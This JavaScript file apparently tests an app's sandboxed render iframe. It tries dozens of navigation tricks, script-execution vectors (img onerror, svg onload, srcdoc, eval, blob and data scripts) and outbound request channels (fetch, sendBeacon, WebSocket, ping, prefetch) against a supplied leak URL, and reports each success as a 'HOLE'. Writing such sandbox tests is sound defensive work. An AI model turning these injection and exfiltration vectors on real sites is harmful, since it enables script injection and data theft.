const note = (text) => parent.postMessage({ note: text }, "*");
const sleep = (ms) => new Promise((done) => setTimeout(done, ms));
const element = (name, more = {}) => Object.assign(document.createElement(name), more);
const add = (name, more) => document.body.appendChild(element(name, more));
let leak = "";
const leakTo = (name) => `${leak}?${name}`;

const another = `<!doctype html><script>parent.postMessage({ note: "HOLE another document ran a script" }, "*")</script>`;

const navigations = {
  location: () => (location.href = leakTo("location")),
  "a link": () => add("a", { href: leakTo("link"), textContent: "x" }).click(),
  "a link to a new window": () => add("a", { href: leakTo("blank"), target: "_blank" }).click(),
  "a new window": () => window.open(leakTo("window")),
  "the top page": () => (top.location = leakTo("top")),
  "a form": () => add("form", { action: leakTo("form") }).submit(),
  "a form in a new window": () => add("form", { action: leakTo("form-blank"), target: "_blank", method: "post" }).submit(),
  "a refresh": () => document.head.append(element("meta", { httpEquiv: "refresh", content: `0;url=${leakTo("meta")}` })),
  "a refresh written as text": () => (add("div").innerHTML = `<meta http-equiv="refresh" content="0;url=${leakTo("meta-html")}">`),
  "data:": () => (location.href = `data:text/html,${encodeURIComponent(another)}`),
  "blob:": () => (location.href = URL.createObjectURL(new Blob([another], { type: "text/html" }))),
  "about:srcdoc": () => (location.href = "about:srcdoc"),
  "about:blank": () => (location.href = "about:blank"),
  "javascript:": () => (location.href = `javascript:parent.postMessage({ note: "HOLE javascript: ran" }, "*")`),
  "document.open": () => {
    document.open();
    document.write(another);
    document.close();
  },
  "itself again": () => location.reload(),
  "another page of the app": () => (location.href = new URL("/view/a-guess", location.href)),
  "a phone number": () => (location.href = "tel:123"),
  "a download": () => add("a", { href: "data:text/plain,secret", download: "leaked.txt" }).click(),
};

async function runScripts() {
  window.ran = (by) => note(`HOLE ${by} ran`);
  add("div").innerHTML = `<img src="x" onerror="ran('onerror')"><svg onload="ran('onload')"></svg><a id="js" href="javascript:ran('a javascript: link')">x</a><button id="by" onclick="ran('onclick')">x</button><iframe srcdoc="<script>parent.parent.postMessage({ note: 'HOLE srcdoc ran' }, '*')</script>"></iframe>`;
  window.js.click();
  window.by.click();
  window.by.setAttribute("onclick", "ran('onclick by setAttribute')");
  window.by.click();
  add("script", { textContent: "ran('an added script')" });
  add("script", { src: "data:text/javascript,ran('a data: script')" });
  add("script", { src: URL.createObjectURL(new Blob(["ran('a blob: script')"], { type: "text/javascript" })) });
  for (const [name, run] of Object.entries({ eval: () => (0, eval)("1"), Function: () => new Function("return 1")() })) {
    try {
      run();
      note(`HOLE ${name} ran`);
    } catch {}
  }
  try {
    new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))).onmessage = () => note("HOLE a worker ran");
  } catch {}
  import("data:text/javascript,1").then(() => note("HOLE an import ran"), () => {});
}

function sendRequests() {
  const socket = leakTo("socket").replace("http", "ws");
  const requests = {
    image: () => add("img", { src: leakTo("image") }),
    style: () => add("div").setAttribute("style", `background: url(${leakTo("style")})`),
    sheet: () => add("link", { rel: "stylesheet", href: leakTo("sheet") }),
    import: () => add("style", { textContent: `@import url(${leakTo("import")});` }),
    font: () => new FontFace("out", `url(${leakTo("font")})`).load(),
    fetch: () => fetch(leakTo("fetch"), { mode: "no-cors" }),
    beacon: () => navigator.sendBeacon(leakTo("beacon"), "secret"),
    socket: () => new WebSocket(socket),
    events: () => new EventSource(leakTo("events")),
    script: () => add("script", { src: leakTo("script") }),
    module: () => import(leakTo("module")),
    ...Object.fromEntries(["modulepreload", "prefetch", "prerender", "preconnect", "dns-prefetch", "icon", "manifest"].map((rel) => [rel, () => add("link", { rel, href: leakTo(rel) })])),
    preload: () => add("link", { rel: "preload", as: "image", href: leakTo("preload") }),
    media: () => add("video", { src: leakTo("media"), autoplay: true, muted: true }),
    object: () => add("object", { data: leakTo("object") }),
    frame: () => add("iframe", { src: leakTo("frame") }),
    svg: () => (add("div").innerHTML = `<svg><image href="${leakTo("svg")}"></image><use href="${leakTo("use")}#x"></use></svg>`),
    ping: () => add("a", { href: "#", ping: leakTo("ping") }).click(),
  };
  for (const run of Object.values(requests)) {
    try {
      run()?.catch?.(() => {});
    } catch {}
  }
}

meh.on_render(async ({ data }) => {
  if (leak) return;
  ({ leak } = data);
  const navigate = navigations[data.step];
  if (navigate) {
    try {
      navigate();
    } catch {}
    await sleep(100);
    window.isStill = true;
    return;
  }
  await runScripts();
  sendRequests();
  await sleep(300);
  note("done");
});
note(`navigations: ${JSON.stringify(Object.keys(navigations))}`);
